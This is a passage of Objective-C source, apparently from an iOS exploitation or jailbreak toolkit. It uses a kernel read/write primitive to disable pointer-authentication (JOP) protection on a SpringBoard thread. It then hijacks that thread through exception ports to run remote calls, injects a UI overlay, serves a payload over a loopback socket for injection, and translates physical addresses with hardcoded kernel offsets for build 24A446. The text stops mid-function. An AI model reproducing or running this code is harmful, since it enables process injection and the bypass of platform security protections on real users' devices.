    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t objcMsgSend, uint64_t receiver, const char *selector,
    NSUInteger argumentCount, uint64_t a1, uint64_t a2, uint64_t a3,
    uint64_t a4, uint64_t *result, krw_log_block_t logger,
    NSError **error) {
    uint64_t arguments[6] = {
        receiver, RCDuoSelector(signer, selector), a1, a2, a3, a4,
    };
    if (!arguments[1]) {
        if (error) *error = RCError(165, [NSString stringWithFormat:
            @"selector translation failed for %s", selector]);
        return NO;
    }
    return RCDuoRemoteDispatch(
        signer, targetThread, targetOriginalOptions, exceptionPort,
        pending, pendingActive, objcMsgSend, arguments, 2 + argumentCount,
        NULL, 0, result, logger, error,
        [NSString stringWithFormat:@"objc:%s", selector]);
}

static BOOL RCDuoRemotePhasePause(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t seconds, uint64_t difftimeFn, uint64_t runLoopFn,
    uint64_t runLoopMode,
    krw_log_block_t logger, NSError **error, NSString *phase) {
    /* On 24A446, entering a nested final commit loop after unhiding the
     * overlay can suspend SpringBoard past its watchdog deadline.  Reject
     * that phase before replying to the pending exception.  The overlay path
     * below commits through SpringBoard's restored outer run loop instead. */
    if (KRWDuoRemoteCallCurrentTarget() ==
            KRWDuoRemoteCallTarget24A446 &&
        [phase isEqualToString:@"phase-3-commit"]) {
        if (error) *error = RCError(170,
            @"24A446 final nested run loop is disabled");
        return NO;
    }
    /* Returning the target to its original main-loop state and then setting
     * AST_GUARD races a sleeping iPhone19,4 thread: machine.cpu_data is null
     * while it is off-CPU, so a raw AST store has no deterministic wakeup.
     * Run the target's main loop as a remote call instead. It services UI
     * work for the same 12-second check-in interval, then returns to our PACed
     * 0x401 sentinel and leaves a normal BAD_ACCESS pending for the next call.
     * difftime seeds d0 without requiring an ARM_NEON_STATE64 reply. */
    uint64_t arguments[2] = {seconds, 0};
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, difftimeFn, arguments, 2, NULL, 0,
            NULL, logger, error,
            [phase stringByAppendingString:@"-duration"])) {
        return NO;
    }
    arguments[0] = runLoopMode;
    arguments[1] = 0; /* returnAfterSourceHandled = false */
    uint64_t reason = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, runLoopFn, arguments, 2, NULL, 0,
            &reason, logger, error,
            [phase stringByAppendingString:@"-run-loop"])) {
        return NO;
    }
    RCLog(logger,
        @"RC DUO CALL phase=%@ resumed=1 method=remote-run-loop seconds=%u reason=%llu",
        phase, (unsigned)seconds, reason);
    return YES;
}

static BOOL RCDuoEnableNoPtrauthThreadState(
    uint64_t targetThread, uint64_t originalMachineFlagsWord,
    krw_log_block_t logger, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t desired = originalMachineFlagsWord |
        (uint64_t)RCArmMachineThreadDisableUserJOP;
    BOOL alreadyEnabled = desired == originalMachineFlagsWord;
    if (!alreadyEnabled &&
        !RCWrite64(targetThread + o->thread_machine_flags, desired, error,
                   @"target ARM_MACHINE_THREAD_DISABLE_USER_JOP")) {
        return NO;
    }
    uint64_t readback = 0;
    if (!RCRead64(targetThread + o->thread_machine_flags, &readback, error,
                  @"target machine flags readback") ||
        readback != desired) {
        if (error && !*error) *error = RCError(168,
            [NSString stringWithFormat:
                @"target no-ptrauth flag readback mismatch: got=0x%016llx expected=0x%016llx",
                readback, desired]);
        return NO;
    }
    RCLog(logger,
        @"RC DUO STATE_MODE no_ptrauth=1 already=%d machine_word=0x%016llx persistent=target-lifetime",
        alreadyEnabled, readback);
    return YES;
}

static BOOL RCDuoRunOverlay(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    void (^progress)(NSInteger), krw_log_block_t logger, NSError **error) {
    uint64_t objcMsgSend = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                         "objc_msgSend");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t memsetFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memset");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn)
        setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t difftimeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                         "difftime");
    uint64_t atofFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "atof");
    uint64_t runLoopFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "CFRunLoopRunInMode");
    void *runLoopModeSymbol = dlsym(
        RTLD_DEFAULT, "kCFRunLoopDefaultMode");
    uint64_t runLoopMode = runLoopModeSymbol ?
        *(uint64_t *)runLoopModeSymbol : 0;
    if (!objcMsgSend || !mallocFn || !memsetFn || !setjmpFn ||
        !difftimeFn || !atofFn || !runLoopFn || !runLoopMode) {
        if (error) *error = RCError(164,
            @"shared-cache call targets were unavailable");
        return NO;
    }
    if (!RCDuoTranslateSharedCacheAddress(
            signer, runLoopMode, NO, &runLoopMode, error,
            @"kCFRunLoopDefaultMode")) return NO;

    uint64_t appClass = RCDuoClass(signer, "UIApplication");
    uint64_t windowClass = RCDuoClass(signer, "UIWindow");
    uint64_t imageClass = RCDuoClass(signer, "UIImage");
    uint64_t imageViewClass = RCDuoClass(signer, "UIImageView");
    uint64_t configurationClass = RCDuoClass(
        signer, "UIImageSymbolConfiguration");
    uint64_t stringClass = RCDuoClass(signer, "NSString");
    uint64_t numberClass = RCDuoClass(signer, "NSNumber");
    uint64_t animationClass = RCDuoClass(signer, "CABasicAnimation");
    uint64_t timingClass = RCDuoClass(signer, "CAMediaTimingFunction");
    if (!appClass || !windowClass || !imageClass || !imageViewClass ||
        !stringClass || !numberClass || !animationClass) {
        if (error) *error = RCError(165, @"UIKit class resolution failed");
        return NO;
    }

    void *linearSymbol = dlsym(RTLD_DEFAULT,
                               "kCAMediaTimingFunctionLinear");
    uint64_t linearName = linearSymbol ? *(uint64_t *)linearSymbol : 0;
    if (linearName && !RCDuoTranslateSharedCacheAddress(
            signer, linearName, NO, &linearName, error,
            @"kCAMediaTimingFunctionLinear")) return NO;
    NSString *imagePath = [NSBundle.mainBundle
        pathForResource:@"revealer_squircle" ofType:@"png"];
    if (!imagePath.length) {
        if (error) *error = RCError(166, @"overlay image is missing");
        return NO;
    }

    char table[RCDuoOverlayTableMax] = {0};
    size_t length = 0;
    const char *path = imagePath.fileSystemRepresentation;
    size_t pathLength = strlen(path) + 1;
    if (pathLength >= sizeof(table)) return NO;
    memcpy(table, path, pathLength);
    length = pathLength;
#define RC_DUO_APPEND_TEXT(variable, text) \
    size_t variable = length; \
    memcpy(table + length, text, sizeof(text)); \
    length += sizeof(text)
    RC_DUO_APPEND_TEXT(offsetKeyX, "position.x");
    RC_DUO_APPEND_TEXT(offsetKeyY, "position.y");
    RC_DUO_APPEND_TEXT(offsetKeyBX, "x");
    RC_DUO_APPEND_TEXT(offsetKeyBY, "y");
    RC_DUO_APPEND_TEXT(offsetDurationX, "2.4");
    RC_DUO_APPEND_TEXT(offsetDurationY, "3.2");
    RC_DUO_APPEND_TEXT(offsetStar, "star.fill");
#undef RC_DUO_APPEND_TEXT
    if (length > sizeof(table)) return NO;

    uint64_t result = 0;
    uint64_t arguments[8] = {0};
    if (progress) progress(1);
    arguments[0] = 0x400;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, mallocFn, arguments, 1,
            NULL, 0, &result, logger, error, @"malloc")) return NO;
    uint64_t buffer = result;
    if (!buffer) return NO;
    arguments[0] = buffer;
    arguments[1] = 0;
    arguments[2] = 0x400;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, memsetFn, arguments, 3,
            NULL, 0, NULL, logger, error, @"memset")) return NO;
    NSUInteger spills = (length + RCDuoOverlaySpillBytes - 1) /
        RCDuoOverlaySpillBytes;
    for (NSUInteger spill = 0; spill < spills; ++spill) {
        uint64_t data[10] = {0};
        size_t amount = length - spill * RCDuoOverlaySpillBytes;
        if (amount > RCDuoOverlaySpillBytes)
            amount = RCDuoOverlaySpillBytes;
        memcpy(data, table + spill * RCDuoOverlaySpillBytes, amount);
        arguments[0] = buffer + spill * RCDuoOverlaySpillBytes;
        if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, setjmpFn, arguments, 1,
                data, 10, NULL, logger, error, @"setjmp-spill")) return NO;
    }

    uint64_t app = 0, windows = 0, host = 0, scene = 0, window = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, appClass,
            "sharedApplication", 0, 0, 0, 0, 0, &app, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, app,
            "windows", 0, 0, 0, 0, 0, &windows, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, windows,
            "firstObject", 0, 0, 0, 0, 0, &host, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, host,
            "windowScene", 0, 0, 0, 0, 0, &scene, logger, error) || !scene ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, windowClass,
            "alloc", 0, 0, 0, 0, 0, &window, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, window,
            "initWithWindowScene:", 1, scene, 0, 0, 0, &window, logger,
            error) || !window) return NO;
    arguments[0] = 1000000;
    arguments[1] = 0;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, difftimeFn, arguments, 2,
            NULL, 0, NULL, logger, error, @"window-level") ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, window,
            "setWindowLevel:", 0, 0, 0, 0, 0, NULL, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, window,
            "setUserInteractionEnabled:", 1, 0, 0, 0, 0, NULL, logger,
            error)) return NO;

    if (!RCDuoRemotePhasePause(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive,
            RCDuoOverlayPhasePauseSeconds, difftimeFn, runLoopFn,
            runLoopMode, logger, error, @"phase-1")) return NO;
    if (progress) progress(2);

    uint64_t pathString = 0, image = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, stringClass,
            "stringWithUTF8String:", 1, buffer, 0, 0, 0, &pathString,
            logger, error)) return NO;
    if (pathString && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, imageClass,
            "imageWithContentsOfFile:", 1, pathString, 0, 0, 0, &image,
            logger, error)) return NO;
    if (!image) {
        uint64_t star = 0, configuration = 0;
        if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, objcMsgSend,
                stringClass, "stringWithUTF8String:", 1,
                buffer + offsetStar, 0, 0, 0, &star, logger, error)) return NO;
        if (configurationClass) {
            arguments[0] = 100;
            arguments[1] = 0;
            if (!RCDuoRemoteDispatch(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, difftimeFn, arguments, 2, NULL, 0, NULL,
                    logger, error, @"symbol-size") ||
                !RCDuoRemoteMessage(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, objcMsgSend, configurationClass,
                    "configurationWithPointSize:", 0, 0, 0, 0, 0,
                    &configuration, logger, error)) return NO;
        }
        if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, objcMsgSend,
                imageClass, configuration ?
                    "systemImageNamed:withConfiguration:" :
                    "systemImageNamed:", configuration ? 2 : 1,
                star, configuration, 0, 0, &image, logger, error)) return NO;
    }
    if (!image) return NO;
    uint64_t cgImage = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, image,
            "CGImage", 0, 0, 0, 0, 0, &cgImage, logger, error)) return NO;
    if (cgImage) {
        arguments[0] = 2;
        arguments[1] = 0;
        if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, difftimeFn, arguments,
                2, NULL, 0, NULL, logger, error, @"image-scale")) return NO;
        uint64_t scaled = 0;
        if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, objcMsgSend,
                imageClass, "imageWithCGImage:scale:orientation:", 2,
                cgImage, 0, 0, 0, &scaled, logger, error)) return NO;
        if (scaled) image = scaled;
    }
    uint64_t imageView = 0, layer = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend,
            imageViewClass, "alloc", 0, 0, 0, 0, 0, &imageView, logger,
            error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, imageView,
            "initWithImage:", 1, image, 0, 0, 0, &imageView, logger,
            error) || !imageView ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, window,
            "addSubview:", 1, imageView, 0, 0, 0, NULL, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, imageView,
            "layer", 0, 0, 0, 0, 0, &layer, logger, error)) return NO;

    uint64_t keyX = 0, keyY = 0, animationX = 0;
    uint64_t number50 = 0, number325 = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, stringClass,
            "stringWithUTF8String:", 1, buffer + offsetKeyX, 0, 0, 0,
            &keyX, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, stringClass,
            "stringWithUTF8String:", 1, buffer + offsetKeyY, 0, 0, 0,
            &keyY, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend,
            animationClass, "animationWithKeyPath:", 1, keyX, 0, 0, 0,
            &animationX, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, numberClass,
            "numberWithInt:", 1, 50, 0, 0, 0, &number50, logger, error))
        return NO;
    if (animationX && number50 && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationX,
            "setFromValue:", 1, number50, 0, 0, 0, NULL, logger, error))
        return NO;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, numberClass,
            "numberWithInt:", 1, 325, 0, 0, 0, &number325, logger, error))
        return NO;

    if (!RCDuoRemotePhasePause(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive,
            RCDuoOverlayPhasePauseSeconds, difftimeFn, runLoopFn,
            runLoopMode, logger, error, @"phase-2")) return NO;
    if (progress) progress(3);

    if (animationX && number325 && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationX, "setToValue:",
            1, number325, 0, 0, 0, NULL, logger, error)) return NO;
    arguments[0] = buffer + offsetDurationX;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, atofFn, arguments, 1,
            NULL, 0, NULL, logger, error, @"duration-x") ||
        (animationX && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationX, "setDuration:", 0, 0, 0, 0, 0, NULL,
            logger, error))) return NO;
    arguments[0] = 1000000000;
    arguments[1] = 0;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, difftimeFn, arguments, 2,
            NULL, 0, NULL, logger, error, @"repeat-duration-x") ||
        (animationX && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationX, "setRepeatDuration:", 0, 0, 0, 0, 0,
            NULL, logger, error)) ||
        (animationX && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationX, "setAutoreverses:", 1, 1, 0, 0, 0,
            NULL, logger, error))) return NO;

    uint64_t timing = 0;
    if (timingClass && linearName && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, timingClass,
            "functionWithName:", 1, linearName, 0, 0, 0, &timing, logger,
            error)) return NO;
    if (animationX && timing && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationX,
            "setTimingFunction:", 1, timing, 0, 0, 0, NULL, logger,
            error)) return NO;

    /* The remaining phase performs enough exception round trips to exceed
     * SpringBoard's watchdog window on a busy device. Service its main run
     * loop once here while the overlay is still hidden. */
    if (!RCDuoRemotePhasePause(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, 1, difftimeFn, runLoopFn,
            runLoopMode, logger, error, @"phase-3-checkin")) return NO;

    uint64_t keyBX = 0, keyBY = 0, animationY = 0, number617 = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, stringClass,
            "stringWithUTF8String:", 1, buffer + offsetKeyBX, 0, 0, 0,
            &keyBX, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend,
            animationClass, "animationWithKeyPath:", 1, keyY, 0, 0, 0,
            &animationY, logger, error)) return NO;
    if (animationY && number50 && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationY,
            "setFromValue:", 1, number50, 0, 0, 0, NULL, logger, error))
        return NO;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, numberClass,
            "numberWithInt:", 1, 617, 0, 0, 0, &number617, logger, error))
        return NO;
    if (animationY && number617 && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationY, "setToValue:",
            1, number617, 0, 0, 0, NULL, logger, error)) return NO;
    arguments[0] = buffer + offsetDurationY;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, atofFn, arguments, 1,
            NULL, 0, NULL, logger, error, @"duration-y") ||
        (animationY && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationY, "setDuration:", 0, 0, 0, 0, 0, NULL,
            logger, error))) return NO;
    arguments[0] = 1000000000;
    arguments[1] = 0;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, difftimeFn, arguments, 2,
            NULL, 0, NULL, logger, error, @"repeat-duration-y") ||
        (animationY && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationY, "setRepeatDuration:", 0, 0, 0, 0, 0,
            NULL, logger, error)) ||
        (animationY && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationY, "setAutoreverses:", 1, 1, 0, 0, 0,
            NULL, logger, error))) return NO;
    if (animationY && timing && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationY,
            "setTimingFunction:", 1, timing, 0, 0, 0, NULL, logger,
            error)) return NO;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, stringClass,
            "stringWithUTF8String:", 1, buffer + offsetKeyBY, 0, 0, 0,
            &keyBY, logger, error)) return NO;
    if (layer && animationX && keyBX && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, layer,
            "addAnimation:forKey:", 2, animationX, keyBX, 0, 0, NULL,
            logger, error)) return NO;
    if (layer && animationY && keyBY && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, layer,
            "addAnimation:forKey:", 2, animationY, keyBY, 0, 0, NULL,
            logger, error)) return NO;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, window,
            "setHidden:", 1, 0, 0, 0, 0, NULL, logger, error)) return NO;
    /* Do not enter another nested SpringBoard run loop after unhiding the
     * window.  Restore the captured outer main-loop state immediately; that
     * loop performs the normal CoreAnimation commit without keeping the
     * watchdog dependency on this app alive. */
    RCLog(logger,
        @"RC DUO CALL overlay=PASS window=0x%016llx image_view=0x%016llx restore=outer-run-loop",
        window, imageView);
    return YES;
}

typedef struct {
    const uint8_t *data;
    size_t size;
    int listenFd;
    pthread_t thread;
    BOOL threadStarted;
    _Atomic int stop;
    _Atomic int served;
    uint16_t port;
    char message[512];
    size_t messageLength;
} RCDuoPayloadServer;

static void *RCDuoPayloadServerThread(void *rawServer) {
    RCDuoPayloadServer *server = rawServer;
    while (!atomic_load_explicit(&server->stop, memory_order_acquire)) {
        struct pollfd descriptor = { .fd = server->listenFd, .events = POLLIN };
        int ready = poll(&descriptor, 1, 100);
        if (ready <= 0) continue;
        int client = accept(server->listenFd, NULL, NULL);
        if (client < 0) {
            if (errno == EINTR) continue;
            break;
        }
        int one = 1;
        setsockopt(client, SOL_SOCKET, SO_NOSIGPIPE, &one, sizeof(one));
        struct timeval sendTimeout = { .tv_sec = 3, .tv_usec = 0 };
        setsockopt(client, SOL_SOCKET, SO_SNDTIMEO,
                   &sendTimeout, sizeof(sendTimeout));
        size_t sent = 0;
        while (sent < server->size &&
               !atomic_load_explicit(&server->stop, memory_order_acquire)) {
            ssize_t count = send(client, server->data + sent,
                                 server->size - sent, 0);
            if (count > 0) {
                sent += (size_t)count;
                continue;
            }
            if (count < 0 && errno == EINTR) continue;
            break;
        }
        if (sent == server->size) {
            struct timeval receiveTimeout = { .tv_sec = 2, .tv_usec = 0 };
            setsockopt(client, SOL_SOCKET, SO_RCVTIMEO,
                       &receiveTimeout, sizeof(receiveTimeout));
            while (server->messageLength < sizeof(server->message) - 1) {
                ssize_t count = recv(client,
                    server->message + server->messageLength,
                    sizeof(server->message) - 1 - server->messageLength, 0);
                if (count > 0) {
                    server->messageLength += (size_t)count;
                    continue;
                }
                if (count < 0 && errno == EINTR) continue;
                break;
            }
            server->message[server->messageLength] = '\0';
        }
        close(client);
        atomic_store_explicit(&server->served,
            sent == server->size ? 1 : -1, memory_order_release);
        break;
    }
    return NULL;
}

static BOOL RCDuoPayloadServerStart(RCDuoPayloadServer *server,
                                    const uint8_t *data, size_t size,
                                    NSError **error) {
    memset(server, 0, sizeof(*server));
    server->listenFd = -1;
    server->data = data;
    server->size = size;
    if (!data || size == 0) {
        if (error) *error = RCError(210, @"empty payload for injection");
        return NO;
    }
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) {
        if (error) *error = RCError(210, [NSString stringWithFormat:
            @"payload listener socket failed errno=%d", errno]);
        return NO;
    }
    struct sockaddr_in address = {0};
    address.sin_len = sizeof(address);
    address.sin_family = AF_INET;
    address.sin_port = 0;
    address.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (bind(fd, (struct sockaddr *)&address, sizeof(address)) != 0) {
        int bindError = errno;
        close(fd);
        if (error) *error = RCError(211, [NSString stringWithFormat:
            @"payload listener bind failed errno=%d", bindError]);
        return NO;
    }
    socklen_t length = sizeof(address);
    if (getsockname(fd, (struct sockaddr *)&address, &length) != 0 ||
        listen(fd, 1) != 0) {
        int listenError = errno;
        close(fd);
        if (error) *error = RCError(212, [NSString stringWithFormat:
            @"payload listener setup failed errno=%d", listenError]);
        return NO;
    }
    server->listenFd = fd;
    server->port = ntohs(address.sin_port);
    int createResult = pthread_create(&server->thread, NULL,
                                      RCDuoPayloadServerThread, server);
    if (createResult != 0) {
        close(fd);
        server->listenFd = -1;
        if (error) *error = RCError(213, [NSString stringWithFormat:
            @"payload listener thread failed errno=%d", createResult]);
        return NO;
    }
    server->threadStarted = YES;
    return YES;
}

static void RCDuoPayloadServerStop(RCDuoPayloadServer *server) {
    if (!server) return;
    atomic_store_explicit(&server->stop, 1, memory_order_release);
    if (server->listenFd >= 0) shutdown(server->listenFd, SHUT_RDWR);
    if (server->threadStarted) {
        pthread_join(server->thread, NULL);
        server->threadStarted = NO;
    }
    if (server->listenFd >= 0) {
        close(server->listenFd);
        server->listenFd = -1;
    }
}

static BOOL RCDuoResolveRemoteSymbol(const char *name, uint64_t *address,
                                     NSError **error) {
    void *symbol = dlsym(RTLD_DEFAULT, name);
    if (!symbol) {
        if (error) *error = RCError(214, [NSString stringWithFormat:
            @"shared-cache symbol %s was unavailable", name]);
        return NO;
    }
    *address = (uint64_t)(uintptr_t)symbol;
    return YES;
}

static BOOL RCDuoCallRemote(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t function, uint64_t a0, uint64_t a1, uint64_t a2,
    uint64_t a3, uint64_t *result, krw_log_block_t logger,
    NSError **error, NSString *label) {
    uint64_t arguments[4] = { a0, a1, a2, a3 };
    return RCDuoRemoteDispatch(
        signer, targetThread, targetOriginalOptions, exceptionPort,
        pending, pendingActive, function, arguments, 4, NULL, 0,
        result, logger, error, label);
}

static BOOL RCDuoRemoteSpill(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t targetAddress, const uint8_t *bytes, size_t size,
    uint64_t setjmpFn, krw_log_block_t logger, NSError **error) {
    enum { kSpillBytes = 80 };
    size_t spills = (size + kSpillBytes - 1) / kSpillBytes;
    for (size_t spill = 0; spill < spills; ++spill) {
        uint64_t registers[10] = {0};
        size_t offset = spill * kSpillBytes;
        size_t amount = size - offset;
        if (amount > kSpillBytes) amount = kSpillBytes;
        memcpy(registers, bytes + offset, amount);
        uint64_t arguments[1] = { targetAddress + offset };
        if (!RCDuoRemoteDispatch(
                signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, setjmpFn,
                arguments, 1, registers, 10, NULL, logger, error,
                [NSString stringWithFormat:@"inject-spill-%zu", spill])) {
            return NO;
        }
    }
    return YES;
}

static BOOL RCDuoPaptTranslate(
    uint64_t pa, uint64_t *vaOut, krw_log_block_t logger,
    NSError **error) {
    /* libsptm's physical aperture table (PAPT) is piecewise linear: each
     * 24-byte range entry holds paddr_start, papt_start and a 32-bit page
     * count (16 KiB pages).  The kernel globals below are libsptm's
     * count/ranges pointers; the exact 24A446 code is sptm_phystokv at
     * 0xfffffff00b000258. */
    const uint64_t countPtrAddr = UINT64_C(0xfffffff007d93780);
    const uint64_t rangesPtrAddr = UINT64_C(0xfffffff007d93788);
    const uint64_t slide = krw_info().kernelSlide;
    uint64_t countPtr = 0, rangesPtr = 0;
    uint32_t count = 0;
    if (!RCRead64(countPtrAddr + slide, &countPtr, error,
                  @"papt count ptr") ||
        !RCRead64(rangesPtrAddr + slide, &rangesPtr, error,
                  @"papt ranges ptr")) {
        return NO;
    }
    if (!RCIsKernelPointer(countPtr) || !RCIsKernelPointer(rangesPtr)) {
        if (error) *error = RCError(241, [NSString stringWithFormat:
            @"PAPT globals invalid countPtr=0x%016llx rangesPtr=0x%016llx",
            (unsigned long long)countPtr,
            (unsigned long long)rangesPtr]);
        return NO;
    }
    if (!RCRead32(countPtr, &count, error, @"papt count") ||
        count == 0 || count > 64) {
        if (error && *error == nil) {
            *error = RCError(241, [NSString stringWithFormat:
                @"PAPT count invalid count=%u ptr=0x%016llx", count,
                (unsigned long long)countPtr]);
        }
        return NO;
    }
    static BOOL loggedRanges = NO;
    BOOL matched = NO;
    uint64_t matchedVA = 0;
    uint32_t matchedIndex = 0;
    for (uint32_t index = 0; index < count; ++index) {
        uint64_t entryAddress = rangesPtr + (uint64_t)index * 24;
        uint64_t paddrStart = 0, paptStart = 0;
        uint32_t pages = 0;
        if (!RCRead64(entryAddress, &paddrStart, error,
                      @"papt range paddr") ||
            !RCRead64(entryAddress + 8, &paptStart, error,
                      @"papt range papt") ||
